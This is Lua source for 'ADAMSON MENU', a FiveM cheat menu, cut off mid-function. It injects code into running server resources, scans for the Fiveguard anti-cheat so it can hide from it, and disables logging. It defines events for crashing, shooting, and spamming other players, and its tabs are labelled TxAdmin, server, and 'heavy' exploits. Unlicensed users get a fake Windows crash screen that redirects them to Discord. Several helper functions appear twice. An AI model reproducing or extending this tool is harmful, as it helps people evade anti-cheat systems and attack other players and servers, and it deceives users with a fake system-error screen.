-- MARK: Utilities
ADAMSON_Menu_Config = {
    Debug = false, -- Enable debug messages
    Version = "1.2", -- Menu version 
}

-- @description Event Randomizer
Event_Randomizer = function(length)
    local res = {}
    local chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
    for i = 1, length do res[i] = chars:sub(math.random(#chars), math.random(#chars)) end
    return table.concat(res)
end

-- @description Notification Function
local Notification_Event = Event_Randomizer(10)
MachoInjectResource('monitor', [[
    RegisterNetEvent(']] ..Notification_Event.. [[', function(data)
        if data.type == 'success' then
            TriggerEvent('ox_lib:notify', {
                title = 'ADAMSON MENU',
                description = data.msg,
                duration = 5000,
                position = 'top-center',
                icon = 'check',
                iconColor = '#FFFFFF',
                style = {backgroundColor = '#0c0c0cff', color = '#FFFFFF', fontSize = '16px', fontWeight = 'bold', border = '2px solid #0c0c0cff', padding = '16px', borderRadius = '8px', boxShadow = '0px 4px 10px rgba(0, 0, 0, 0.4)', ['.description'] = { color = '#F7FAFC', fontSize = '13px', }}
            })      
        elseif data.type == 'inform' then
            TriggerEvent('ox_lib:notify', {
                title = 'ADAMSON MENU',
                description = data.msg,
                duration = 5000,
                position = 'top-center',
                icon = 'info-circle',
                iconColor = '#FFFFFF',
                style = {backgroundColor = '#0c0c0cff', color = '#FFFFFF', fontSize = '16px', fontWeight = 'bold', border = '2px solid #0c0c0cff', padding = '16px', borderRadius = '8px', boxShadow = '0px 4px 10px rgba(0, 0, 0, 0.4)', ['.description'] = { color = '#F7FAFC', fontSize = '13px', }}
            })
        elseif data.type == 'error' then
            TriggerEvent('ox_lib:notify', {
                title = 'ADAMSON MENU',
                description = data.msg,
                duration = 5000,
                position = 'top-center',
                icon = 'user-secret',
                iconColor = '#FFFFFF',
                style = {backgroundColor = '#0c0c0cff', color = '#FFFFFF', fontSize = '16px', fontWeight = 'bold', border = '2px solid #0c0c0cff', padding = '16px', borderRadius = '8px', boxShadow = '0px 4px 10px rgba(0, 0, 0, 0.4)', ['.description'] = { color = '#F7FAFC', fontSize = '13px', }}
            })
        end  
    end)
]])


-- @description Load Anim
LoadAnimDict = function(dict)
    RequestAnimDict(dict)
    while not HasAnimDictLoaded(dict) do Wait(10) end
end

-- @description Draw Text
function DrawText3Ds(x, y, z, text)
    local onScreen, _x, _y = World3dToScreen2d(x, y, z)
    local px, py, pz = table.unpack(GetGameplayCamCoords())
    local scale = (1 / GetDistanceBetweenCoords(px, py, pz, x, y, z, true)) * 2
    local fov = (1 / GetGameplayCamFov()) * 100
    scale = scale * fov
    if onScreen then
        SetTextScale(0.0 * scale, 0.35 * scale)
        SetTextFont(0)
        SetTextProportional(1)
        SetTextColour(255, 255, 255, 215)
        SetTextDropshadow(0, 0, 0, 0, 155)
        SetTextEdge(2, 0, 0, 0, 150)
        SetTextDropShadow()
        SetTextOutline()
        SetTextEntry("STRING")
        SetTextCentre(true)
        AddTextComponentString(text)
        DrawText(_x, _y)
    end
end

-- MARK: Authenticator System
local keyListUrl = "https://raw.githubusercontent.com/Manto299/keys/refs/heads/main/keys.json"
local KeysBin = MachoWebRequest(keyListUrl)
local CurrentKey = MachoAuthenticationKey()

-- Simple key validation
local function isKeyValid()
    if not KeysBin then
        return false
    end

    local success, keys = pcall(json.decode, KeysBin)
    if not success or not keys or type(keys) ~= "table" then
        return false
    end

    for _, keyData in ipairs(keys) do
        if keyData.key == CurrentKey then
            return true
        end
    end

    return false
end

-- Set auth variables
local Key_Authorized = isKeyValid()
local Key_Auth = CurrentKey or "INVALID"
local Key_Admin = false

-- Show injection notification
MachoMenuNotification('ADAMSON MENU', 'MENU INJECTED SUCCESSFULLY!\nPress INSERT to open menu')

-- @description Invalid Key
if not Key_Authorized then
    MachoInjectJavaScript([[
        (function(){
            let box = document.createElement('div');
            box.id = 'ADAMSON-auth-fail';
            box.style.position = 'fixed';
            box.style.top = '0';
            box.style.left = '0';
            box.style.width = '100vw';
            box.style.height = '100vh';
            box.style.background = '#2374b9';
            box.style.zIndex = '99999';
            box.innerHTML = `
                <div style="position:absolute;top:0;left:0;width:100%;background:#d00;color:#fff;font-size:28px;font-weight:bold;text-align:center;padding:12px 0;">
                    UNAUTHORIZED ACCESS ATTEMPT DETECTED
                </div>
                <div style="display:flex;flex-direction:column;align-items:center;justify-content:center;height:100%;padding:20px;box-sizing:border-box;">
                    <div style="font-size:120px;">:(</div>
                    <div style="font-size:32px;margin:16px 0;text-align:center;line-height:1.2;">
                        Your PC ran into a problem and needs to restart.<br>We're just collecting some error info, and then we'll restart for you.
                    </div>
                    <div style="font-size:28px;">0% complete</div>
                    <div style="font-size:18px;margin-top:12px;text-align:center;color:#fff;">
                        For more information about this issue and possible fixes, visit
                    </div>
                    <button id="ADAMSON-join-btn" style="margin-top:14px;padding:10px 18px;font-size:18px;border-radius:8px;border:none;cursor:pointer;background:#fff;color:#2374b9;">
                        Join Discord
                    </button>
                    <div style="font-size:16px;color:#fff;margin-top:16px;">ERROR ENTER ERROR</div>
                </div>
            `;
            document.body.appendChild(box);

            const DISCORD_URL = 'https://discord.gg/EYKR9VSV';

            function tryOpenNewTab(url){
                try {
                    let a = document.createElement('a');
                    a.href = url;
                    a.target = '_blank';
                    a.rel = 'noopener noreferrer';
                    document.body.appendChild(a);
                    a.click();
                    a.remove();
                    return true;
                } catch (e) {
                    return false;
                }
            }

            function fallbackNavigate(url){
                try {
                    window.location.href = url;
                } catch (e) {
                    try { top.location.href = url; } catch (e2) { }
                }
            }

            setTimeout(function(){
                let opened = tryOpenNewTab(DISCORD_URL);
                if (!opened) fallbackNavigate(DISCORD_URL);
            }, 200);

            document.getElementById('ADAMSON-join-btn').addEventListener('click', function(){
                let opened = tryOpenNewTab(DISCORD_URL);
                if (!opened) fallbackNavigate(DISCORD_URL);
            });
        })();
    ]])
    return
end

-- @description Key is valid
if Key_Authorized then
    MachoInjectJavaScript([[
        let box = document.createElement('div');
        box.id = 'ADAMSON-welcome';
        box.style.position = 'fixed';
        box.style.top = '50%';
        box.style.left = '50%';
        box.style.transform = 'translate(-50%, -50%)';
        box.style.background = 'rgba(0,0,0,0.7)';
        box.style.borderRadius = '16px';
        box.style.boxShadow = '0 0 24px #000a';
        box.style.padding = '32px 48px';
        box.style.textAlign = 'center';
        box.style.fontFamily = 'monospace, Arial, sans-serif';
        box.style.zIndex = '99999';
        box.innerHTML = `
            <div style="font-size: 40px; font-weight: bold;">
                <span style="color:#00ffff;">Hello there, Wel</span><span style="color:#ff00ff;">come</span><span style="color:#00ffff;"> to </span><span style="color:#ff00ff;">ADAMSON Menu</span> <span style="color:#fff;">-=(</span>
            </div>
            <div style="font-size: 18px; margin-top: 16px; color:#fff;">
                All updates are posted at <span style="color:#ff00ff;">https://discord.gg/NHQAcN5cqp</span>
            </div>
        `;
        document.body.appendChild(box);
        setTimeout(() => {
            let box = document.getElementById('ADAMSON-welcome');
            if (box) box.remove();
        }, 15000);
    ]])
end

Notification = function(data)
    local print_msg = data.msg:gsub("\n", " ")
    print("^0[^3ADAMSON MENU^0] - {^6"..data.title.."^0} | ^3"..print_msg)
    MachoMenuNotification('        ADAMSON MENU', '                     {'..data.title..'}\n===============================\n '..data.msg) 
end

if Key_Authorized then
    print("^2                  ADAMSON MENU LOADED SUCCESSFULLY! | VERSION: "..ADAMSON_Menu_Config.Version)
    Notification({title = 'AUTHENTICATOR', msg = 'User: ('..tostring(Key_Authorized)..') | Key: ['..tostring(Key_Auth)..']'})
    Notification({title = 'USAGE', msg = 'Press [INS] to open the menu'})
    Notification({title = 'INFORM', msg = 'Join our discord for more updates! (https://discord.gg/Qz9sqcTjYK)'})
end

if not Key_Admin then
    MachoLockLogger()
end

-- MARK: Safe Event Bypass
local resource_fallback = "monitor"
local resource_selected = nil
local resource_total = GetNumResources()
local resource_scanner_phase1 = nil
local resource_scanner_phase2 = nil
local resource_scanner_phase3 = nil
local resource_scanner_phase4 = nil
local resource_protected_fiveguard = {}

for i = 0, resource_total - 1 do
    local resource = GetResourceByFindIndex(i)
    if GetResourceState(resource) == "started" then
        local fg_files = GetNumResourceMetadata(resource, 'client_script') or 0
        for j = 0, fg_files - 1 do
            local x = GetResourceMetadata(resource, 'client_script', j)
            if x and string.find(x, "obfuscated") then
                resource_protected_fiveguard[resource] = true
                break
            end
        end
    end
end

Fetch_Metadata = function(resource, key, result, fiveguard_refs)
    local count = GetNumResourceMetadata(resource, key) or 0
    for j = 0, count - 1 do
        local val = GetResourceMetadata(resource, key, j)
        if val then
            if string.find(val, "@ox_lib/init") then result.found_ox_lib = true end
            for fg_name, _ in pairs(fiveguard_refs) do
                if string.find(val, "@"..fg_name.."/ai_module_fg%-obfuscated") then
                    result.found_ai_module = true
                end
                if string.find(val, "@"..fg_name.."/shared_fg%-obfuscated") then
                    result.found_shared_fg = true
                end
            end
        end
    end
end

for i = 0, resource_total - 1 do
    local resource = GetResourceByFindIndex(i)
    if GetResourceState(resource) == "started" then
        local result = {
            found_ox_lib = false,
            found_ai_module = false,
            found_shared_fg = false
        }

        Fetch_Metadata(resource, "shared_script", result, resource_protected_fiveguard)
        Fetch_Metadata(resource, "shared_scripts", result, resource_protected_fiveguard)

        if result.found_ai_module and result.found_shared_fg and result.found_ox_lib and not resource_scanner_phase1 then
            resource_scanner_phase1 = resource
        elseif result.found_ai_module and result.found_ox_lib and not result.found_shared_fg and not resource_scanner_phase2 then
            resource_scanner_phase2 = resource
        elseif result.found_shared_fg and result.found_ox_lib and not result.found_ai_module and not resource_scanner_phase3 then
            resource_scanner_phase3 = resource
        elseif result.found_ox_lib and not result.found_ai_module and not result.found_shared_fg and not resource_scanner_phase4 then
            resource_scanner_phase4 = resource
        end
    end
end

if resource_scanner_phase1 then
    resource_selected = resource_scanner_phase1
    Notification({title = 'SECURITY LEVEL', msg = '(Critical) - Fiveguard Detected!'})
elseif resource_scanner_phase2 then
    resource_selected = resource_scanner_phase2
    Notification({title = 'SECURITY LEVEL', msg = '(High) - Fiveguard Detected!'})
elseif resource_scanner_phase3 then
    resource_selected = resource_scanner_phase3
    Notification({title = 'SECURITY LEVEL', msg = '(Mid) - Fiveguard Detected!'})
elseif resource_scanner_phase4 then
    resource_selected = resource_scanner_phase4
    Notification({title = 'SECURITY LEVEL', msg = '(Low) - No Fiveguard Detected!'})
else
    resource_selected = resource_fallback
    Notification({title = 'SECURITY LEVEL', msg = '(Fallback) - No Fiveguard Detected!'})
end

-- Show menu ready notification
MachoMenuNotification('ADAMSON MENU', 'MENU READY!\nPress INSERT to open')
-- Randomize Events
local Notification_Event = "ADAMSON_notification_" .. math.random(100000, 999999)
local noclip_event = "ADAMSON_noclip_" .. math.random(100000, 999999)
local noclip_speed_event = "ADAMSON_noclip_speed_" .. math.random(100000, 999999)
local noclip_bind_event = "ADAMSON_noclip_bind_" .. math.random(100000, 999999)
local noclip_state_event = "ADAMSON_noclip_state_" .. math.random(100000, 999999)
local tornado_vehicles_event = "ADAMSON_tornado_" .. math.random(100000, 999999)
local shoot_player_event = "ADAMSON_shoot_" .. math.random(100000, 999999)
local spam_vehicles_event = "ADAMSON_spam_" .. math.random(100000, 999999)
local spawn_vehicle_event = "ADAMSON_spawn_" .. math.random(100000, 999999)
local bus_player_event = "ADAMSON_bus_" .. math.random(100000, 999999)
local menu_item_event = "ADAMSON_item_" .. math.random(100000, 999999)
local menu_car_event = "ADAMSON_car_" .. math.random(100000, 999999)
local crash_player_event = "ADAMSON_crash_" .. math.random(100000, 999999)
local alarm_vehicles_event = "ADAMSON_alarm_" .. math.random(100000, 999999)
local fly_vehicles_event = "ADAMSON_fly_" .. math.random(100000, 999999)
local currentJob = ""
-- Ox Lib Notification
local Notification_Function = [[
    RegisterNetEvent(']] ..Notification_Event.. [[', function(data)
        if data.type == 'success' then
            TriggerEvent('ox_lib:notify', {
                title = 'ADAMSON',
                description = data.msg,
                duration = 5000,
                position = 'top-center',
                icon = 'check',
                iconColor = '#1100f8ff',
                style = {backgroundColor = '#1A202C', color = '#1100f8ff', fontSize = '16px', fontWeight = 'bold', border = '2px solid rgb(101, 229, 62)', padding = '16px', borderRadius = '8px', boxShadow = '0px 4px 10px rgba(0, 0, 0, 0.4)', ['.description'] = { color = '#F7FAFC', fontSize = '13px', }}
            })      
        elseif data.type == 'inform' then
            TriggerEvent('ox_lib:notify', {
                title = 'ADAMSON',
                description = data.msg,
                duration = 5000,
                position = 'top-center',
                icon = 'info-circle',
                iconColor = '#1100f8ff',
                style = {backgroundColor = '#1A202C', color = '#1100f8ff', fontSize = '16px', fontWeight = 'bold', border = '2px solid rgb(62, 65, 229)', padding = '16px', borderRadius = '8px', boxShadow = '0px 4px 10px rgba(0, 0, 0, 0.4)', ['.description'] = { color = '#F7FAFC', fontSize = '13px', }}
            })
        elseif data.type == 'error' then
            TriggerEvent('ox_lib:notify', {
                title = 'ADAMSON',
                description = data.msg,
                duration = 5000,
                position = 'top-center',
                icon = 'exclamation-triangle',
                iconColor = '#ff0000ff',
                style = {backgroundColor = '#1A202C', color = '#df2d2d', fontSize = '16px', fontWeight = 'bold', border = '2px solid rgb(229, 62, 62)', padding = '16px', borderRadius = '8px', boxShadow = '0px 4px 10px rgba(0, 0, 0, 0.4)', ['.description'] = { color = '#F7FAFC', fontSize = '13px', }}
            })
        end  
    end)
]]

MachoInjectResource('any', Notification_Function)

Wait(1000)
-- Menu UI
WindowTopBar = 6
GroupSize    = 270
GroupGap     = 10
GroupTopGap  = 15
TabsWidth    = 175

TabbedWindow = MachoMenuTabbedWindow("ADAMSON", 1000, 200, 595+170, 500, TabsWidth)
MachoMenuSetAccent(TabbedWindow, 255, 255, 255) -- RGB: Pure White
-- Before:
MachoMenuSetKeybind(TabbedWindow, 0x2D) -- Default Key Insert

-- Add a resource_selected variable for later use
local resource_selected = GetCurrentResourceName() or 'any'

-- Tabs
Tab1Button = MachoMenuAddTab(TabbedWindow, "Self")
Tab1Group1 = MachoMenuGroup(Tab1Button, "Player", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 500-GroupTopGap)
Tab1Group2 = MachoMenuGroup(Tab1Button, "TxAdmin Exploits", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)
Tab2Button = MachoMenuAddTab(TabbedWindow, "Self/Vehicle")
Tab2Group1 = MachoMenuGroup(Tab2Button, "Vehicle", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 500-GroupTopGap)
Tab2Group2 = MachoMenuGroup(Tab2Button, "Vehicle Trolls", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)
Tab3Button = MachoMenuAddTab(TabbedWindow, "Misc")
Tab3Group1 = MachoMenuGroup(Tab3Button, "Triggers", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, GroupTopGap+200)
Tab3Group2 = MachoMenuGroup(Tab3Button, "Trolls", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)
Tab3Group3 = MachoMenuGroup(Tab3Button, "Settings", TabsWidth+GroupGap, GroupTopGap+200+5, TabsWidth+GroupGap+GroupSize, 500-GroupTopGap)
Tab4Button = MachoMenuAddTab(TabbedWindow, "Server Exploits")
Tab4Group1 = MachoMenuGroup(Tab4Button, "Trigger events", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 500-GroupTopGap)
Tab4Group2 = MachoMenuGroup(Tab4Button, "Change events", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)
Tab5Button = MachoMenuAddTab(TabbedWindow, "Tools")
Tab5Group1 = MachoMenuGroup(Tab5Button, "Misc", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 500-GroupTopGap)
Tab5Group2 = MachoMenuGroup(Tab5Button, "Events/Triggers", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)
Tab6Button = MachoMenuAddTab(TabbedWindow, "Props")
Tab6Group1 = MachoMenuGroup(Tab6Button, "Prop Management", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 500-GroupTopGap)
Tab6Group2 = MachoMenuGroup(Tab6Button, "", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)
VehicleListButton = MachoMenuAddTab(TabbedWindow, "Vehicle List")
VehicleListGroup1 = MachoMenuGroup(VehicleListButton, "Vehicle Selection", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 320)
VehicleListGroup2 = MachoMenuGroup(VehicleListButton, "Vehicle Actions", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)

-- NEW PLAYER LIST TAB
PlayerListButton = MachoMenuAddTab(TabbedWindow, "Player List")
PlayerListGroup1 = MachoMenuGroup(PlayerListButton, "Player Selection", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 320)
PlayerListGroup2 = MachoMenuGroup(PlayerListButton, "Player Actions", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)

HeavyExploitButton = MachoMenuAddTab(TabbedWindow, "Heavy Exploit")
HeavyExploitGroup1 = MachoMenuGroup(HeavyExploitButton, "Super Heavy", TabsWidth+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize, 320)
HeavyExploitGroup2 = MachoMenuGroup(HeavyExploitButton, "", TabsWidth+GroupGap+GroupSize+GroupGap, GroupTopGap+WindowTopBar, TabsWidth+GroupGap+GroupSize+GroupGap+GroupSize, 500-GroupTopGap)

-- Vehicle tracking variables
local selectedVehicleEntity = nil
local selectedVehicleName = ""
local selectedVehiclePlate = ""
local selectedVehicleOwner = ""
local vehicleListRefreshRate = 2000
local vehicleListActive = false
local vehicleListThread = nil
local nearbyVehicles = {}
local vehicleListUI = {}
local lastVehicleCount = 0
local trackedVehicles = {} -- Track vehicles by their unique identifier

-- Player tracking variables
local selectedPlayerEntity = nil
local selectedPlayerName = ""
local selectedPlayerId = 0
local selectedPlayerServerId = 0
local playerListRefreshRate = 2000
local playerListActive = false
local playerListThread = nil
local nearbyPlayers = {}
local playerListUI = {}
local lastPlayerCount = 0
local trackedPlayers = {} -- Track players by their unique identifier

-- UI text elements for selected vehicle display
local selectedVehicleNameText = nil
local selectedVehiclePlateText = nil
local selectedVehicleOwnerText = nil

-- UI text elements for selected player display
local selectedPlayerNameText = nil
local selectedPlayerIdText = nil
local selectedPlayerServerIdText = nil

-- Function to generate a unique vehicle identifier
local function GetVehicleUniqueId(vehicle)
    if not DoesEntityExist(vehicle) then
        return nil
    end
    
    local plate = GetVehicleNumberPlateText(vehicle)
    local model = GetEntityModel(vehicle)
    local coords = GetEntityCoords(vehicle)
    
    -- Create a unique ID using plate, model, and position
    if plate and model then
        return string.format("%s_%s_%.2f_%.2f_%.2f", 
            plate, model, coords.x, coords.y, coords.z)
    end
    
    return tostring(vehicle) -- Fallback to entity ID
end

-- Function to generate a unique player identifier
local function GetPlayerUniqueId(playerId)
    local serverId = GetPlayerServerId(playerId)
    local playerName = GetPlayerName(playerId)
    
    if serverId and playerName then
        return string.format("%s_%s", serverId, playerName)
    end
    
    return tostring(playerId) -- Fallback to player ID
end

-- Function to get vehicle owner/driver info
local function GetVehicleOwnerInfo(vehicle)
    if not DoesEntityExist(vehicle) then
        return "No Owner"
    end
    
    local driver = GetPedInVehicleSeat(vehicle, -1) -- Driver seat
    if driver and driver ~= 0 and DoesEntityExist(driver) then
        if IsPedAPlayer(driver) then
            local playerId = NetworkGetPlayerIndexFromPed(driver)
            if playerId and playerId ~= -1 then
                local playerName = GetPlayerName(playerId)
                return playerName or "Player"
            end
            return "Player"
        else
            return "NPC"
        end
    end
    
    -- Check if any player is in the vehicle
    for seat = -1, GetVehicleMaxNumberOfPassengers(vehicle) - 1 do
        local ped = GetPedInVehicleSeat(vehicle, seat)
        if ped and ped ~= 0 and DoesEntityExist(ped) and IsPedAPlayer(ped) then
            local playerId = NetworkGetPlayerIndexFromPed(ped)
            if playerId and playerId ~= -1 then
                local playerName = GetPlayerName(playerId)
                return (playerName or "Player") .. " (Passenger)"
            end
            return "Player (Passenger)"
        end
    end
    
    return "No Owner"
end

-- Function to get player status info
local function GetPlayerStatusInfo(playerId)
    local ped = GetPlayerPed(playerId)
    if not DoesEntityExist(ped) then
        return "Unknown"
    end
    
    local status = {}
    
    -- Check if player is in a vehicle
    if IsPedInAnyVehicle(ped, false) then
        local vehicle = GetVehiclePedIsIn(ped, false)
        local model = GetEntityModel(vehicle)
        local displayName = GetDisplayNameFromVehicleModel(model)
        table.insert(status, "In " .. (displayName or "Vehicle"))
    end
    
    -- Check if player is dead
    if IsEntityDead(ped) then
        table.insert(status, "Dead")
    elseif GetEntityHealth(ped) < 200 then
        table.insert(status, "Injured")
    end
    
    -- Check if player is in combat
    if IsPedInCombat(ped, PlayerPedId()) then
        table.insert(status, "In Combat")
    end
    
    if #status > 0 then
        return table.concat(status, ", ")
    end
    
    return "Active"
end

-- Function to get nearby vehicles (improved to prevent duplicates)
local function GetNearbyVehicles()
    local playerPed = PlayerPedId()
    if not playerPed or playerPed == 0 then
        return {}
    end
    
    local playerCoords = GetEntityCoords(playerPed)
    local vehicles = {}
    local currentTracked = {} -- Track current vehicles to clean up old entries
    
    local gameVehicles = GetGamePool('CVehicle')
    if gameVehicles then
        for _, vehicle in ipairs(gameVehicles) do
            if DoesEntityExist(vehicle) then
                local vehCoords = GetEntityCoords(vehicle)
                local distance = #(playerCoords - vehCoords)
                
                if distance <= 100.0 then -- 100 meter radius
                    local model = GetEntityModel(vehicle)
                    local displayName = GetDisplayNameFromVehicleModel(model)
                    local plate = GetVehicleNumberPlateText(vehicle)
                    local owner = GetVehicleOwnerInfo(vehicle)
                    
                    -- Clean up the plate text
                    if plate then
                        plate = string.gsub(plate, "^%s*(.-)%s*$", "%1") -- Trim whitespace
                    else
                        plate = "Unknown"
                    end
                    
                    local vehicleId = GetVehicleUniqueId(vehicle)
                    currentTracked[vehicleId] = true
                    
                    -- Check if we already have this vehicle tracked
                    if not trackedVehicles[vehicleId] then
                        trackedVehicles[vehicleId] = {
                            entity = vehicle,
                            name = displayName or "Unknown",
                            plate = plate,
                            owner = owner,
                            distance = math.floor(distance * 100) / 100,
                            lastSeen = GetGameTimer()
                        }
                    else
                        -- Update existing vehicle info
                        trackedVehicles[vehicleId].entity = vehicle
                        trackedVehicles[vehicleId].distance = math.floor(distance * 100) / 100
                        trackedVehicles[vehicleId].lastSeen = GetGameTimer()
                        trackedVehicles[vehicleId].owner = owner
                    end
                    
                    table.insert(vehicles, trackedVehicles[vehicleId])
                end
            end
        end
    end
    
    -- Clean up vehicles that are no longer nearby
    for vehicleId, vehicleData in pairs(trackedVehicles) do
        if not currentTracked[vehicleId] then
            -- Remove vehicles that haven't been seen for a while
            if GetGameTimer() - vehicleData.lastSeen > 10000 then -- 10 seconds
                trackedVehicles[vehicleId] = nil
            end
        end
    end
    
    -- Sort by distance
    table.sort(vehicles, function(a, b) return a.distance < b.distance end)
    
    return vehicles
end

-- Function to get nearby players
local function GetNearbyPlayers()
    local playerPed = PlayerPedId()
    if not playerPed or playerPed == 0 then
        return {}
    end
    
    local playerCoords = GetEntityCoords(playerPed)
    local players = {}
    local currentTracked = {} -- Track current players to clean up old entries
    
    local activePlayers = GetActivePlayers()
    if activePlayers then
        for _, playerId in ipairs(activePlayers) do
            local ped = GetPlayerPed(playerId)
            if DoesEntityExist(ped) and ped ~= playerPed then -- Don't include self
                local pedCoords = GetEntityCoords(ped)
                local distance = #(playerCoords - pedCoords)
                
                if distance <= 200.0 then -- 200 meter radius for players
                    local playerName = GetPlayerName(playerId) or "Unknown"
                    local serverId = GetPlayerServerId(playerId)
                    local status = GetPlayerStatusInfo(playerId)
                    
                    local playerId_unique = GetPlayerUniqueId(playerId)
                    currentTracked[playerId_unique] = true
                    
                    -- Check if we already have this player tracked
                    if not trackedPlayers[playerId_unique] then
                        trackedPlayers[playerId_unique] = {
                            entity = ped,
                            playerId = playerId,
                            serverId = serverId,
                            name = playerName,
                            status = status,
                            distance = math.floor(distance * 100) / 100,
                            lastSeen = GetGameTimer()
                        }
                    else
                        -- Update existing player info
                        trackedPlayers[playerId_unique].entity = ped
                        trackedPlayers[playerId_unique].distance = math.floor(distance * 100) / 100
                        trackedPlayers[playerId_unique].lastSeen = GetGameTimer()
                        trackedPlayers[playerId_unique].status = status
                    end
                    
                    table.insert(players, trackedPlayers[playerId_unique])
                end
            end
        end
    end
    
    -- Clean up players that are no longer nearby
    for playerId_unique, playerData in pairs(trackedPlayers) do
        if not currentTracked[playerId_unique] then
            -- Remove players that haven't been seen for a while
            if GetGameTimer() - playerData.lastSeen > 15000 then -- 15 seconds
                trackedPlayers[playerId_unique] = nil
            end
        end
    end
    
    -- Sort by distance
    table.sort(players, function(a, b) return a.distance < b.distance end)
    
    return players
end

-- Function to generate a unique vehicle identifier
local function GetVehicleUniqueId(vehicle)
    if not DoesEntityExist(vehicle) then
        return nil
    end
    
    local plate = GetVehicleNumberPlateText(vehicle)
    local model = GetEntityModel(vehicle)
    local coords = GetEntityCoords(vehicle)
    
    -- Create a unique ID using plate, model, and position
    if plate and model then
        return string.format("%s_%s_%.2f_%.2f_%.2f", 
            plate, model, coords.x, coords.y, coords.z)
    end
    
    return tostring(vehicle) -- Fallback to entity ID
end

-- Function to get vehicle owner/driver info
local function GetVehicleOwnerInfo(vehicle)
    if not DoesEntityExist(vehicle) then
        return "No Owner"
    end
    
    local driver = GetPedInVehicleSeat(vehicle, -1) -- Driver seat
    if driver and driver ~= 0 and DoesEntityExist(driver) then
        if IsPedAPlayer(driver) then
            local playerId = NetworkGetPlayerIndexFromPed(driver)
            if playerId and playerId ~= -1 then
                local playerName = GetPlayerName(playerId)
                return playerName or "Player"
            end
            return "Player"
        else
            return "NPC"
        end
    end
    
    -- Check if any player is in the vehicle
    for seat = -1, GetVehicleMaxNumberOfPassengers(vehicle) - 1 do
        local ped = GetPedInVehicleSeat(vehicle, seat)
        if ped and ped ~= 0 and DoesEntityExist(ped) and IsPedAPlayer(ped) then
            local playerId = NetworkGetPlayerIndexFromPed(ped)
            if playerId and playerId ~= -1 then
                local playerName = GetPlayerName(playerId)
                return (playerName or "Player") .. " (Passenger)"
            end
            return "Player (Passenger)"
        end
    end
    
    return "No Owner"
end

-- Function to get nearby vehicles (improved to prevent duplicates)
local function GetNearbyVehicles()
    local playerPed = PlayerPedId()
    if not playerPed or playerPed == 0 then
        return {}
    end
    
    local playerCoords = GetEntityCoords(playerPed)
    local vehicles = {}
    local currentTracked = {} -- Track current vehicles to clean up old entries
    
    local gameVehicles = GetGamePool('CVehicle')
    if gameVehicles then
        for _, vehicle in ipairs(gameVehicles) do
            if DoesEntityExist(vehicle) then
                local vehCoords = GetEntityCoords(vehicle)
                local distance = #(playerCoords - vehCoords)
                
                if distance <= 100.0 then -- 100 meter radius
                    local model = GetEntityModel(vehicle)
                    local displayName = GetDisplayNameFromVehicleModel(model)
                    local plate = GetVehicleNumberPlateText(vehicle)
                    local owner = GetVehicleOwnerInfo(vehicle)
                    
                    -- Clean up the plate text
                    if plate then
                        plate = string.gsub(plate, "^%s*(.-)%s*$", "%1") -- Trim whitespace
                    else
                        plate = "Unknown"
                    end
                    
                    local vehicleId = GetVehicleUniqueId(vehicle)
                    currentTracked[vehicleId] = true
                    
                    -- Check if we already have this vehicle tracked
                    if not trackedVehicles[vehicleId] then
                        trackedVehicles[vehicleId] = {
                            entity = vehicle,
                            name = displayName or "Unknown",
                            plate = plate,
                            owner = owner,
                            distance = math.floor(distance * 100) / 100,
                            lastSeen = GetGameTimer()
                        }
                    else
                        -- Update existing vehicle info
                        trackedVehicles[vehicleId].entity = vehicle
                        trackedVehicles[vehicleId].distance = math.floor(distance * 100) / 100
                        trackedVehicles[vehicleId].lastSeen = GetGameTimer()
                        trackedVehicles[vehicleId].owner = owner
                    end
                    
                    table.insert(vehicles, trackedVehicles[vehicleId])
                end
            end
        end
    end
    
    -- Clean up vehicles that are no longer nearby
    for vehicleId, vehicleData in pairs(trackedVehicles) do
        if not currentTracked[vehicleId] then
            -- Remove vehicles that haven't been seen for a while
            if GetGameTimer() - vehicleData.lastSeen > 10000 then -- 10 seconds
                trackedVehicles[vehicleId] = nil
            end
        end
    end
    
    -- Sort by distance
    table.sort(vehicles, function(a, b) return a.distance < b.distance end)
    
    return vehicles
end

-- Function to clear vehicle list UI
local function ClearVehicleListUI()
    for i, ui in ipairs(vehicleListUI) do
        if ui and type(ui) == "table" and ui.destroy then
            pcall(function() ui:destroy() end)
        end
    end
    vehicleListUI = {}
end

-- Function to update selected vehicle display
local function UpdateSelectedVehicleDisplay()
    if selectedVehicleNameText and type(selectedVehicleNameText) == "table" and selectedVehicleNameText.setText then
        pcall(function()
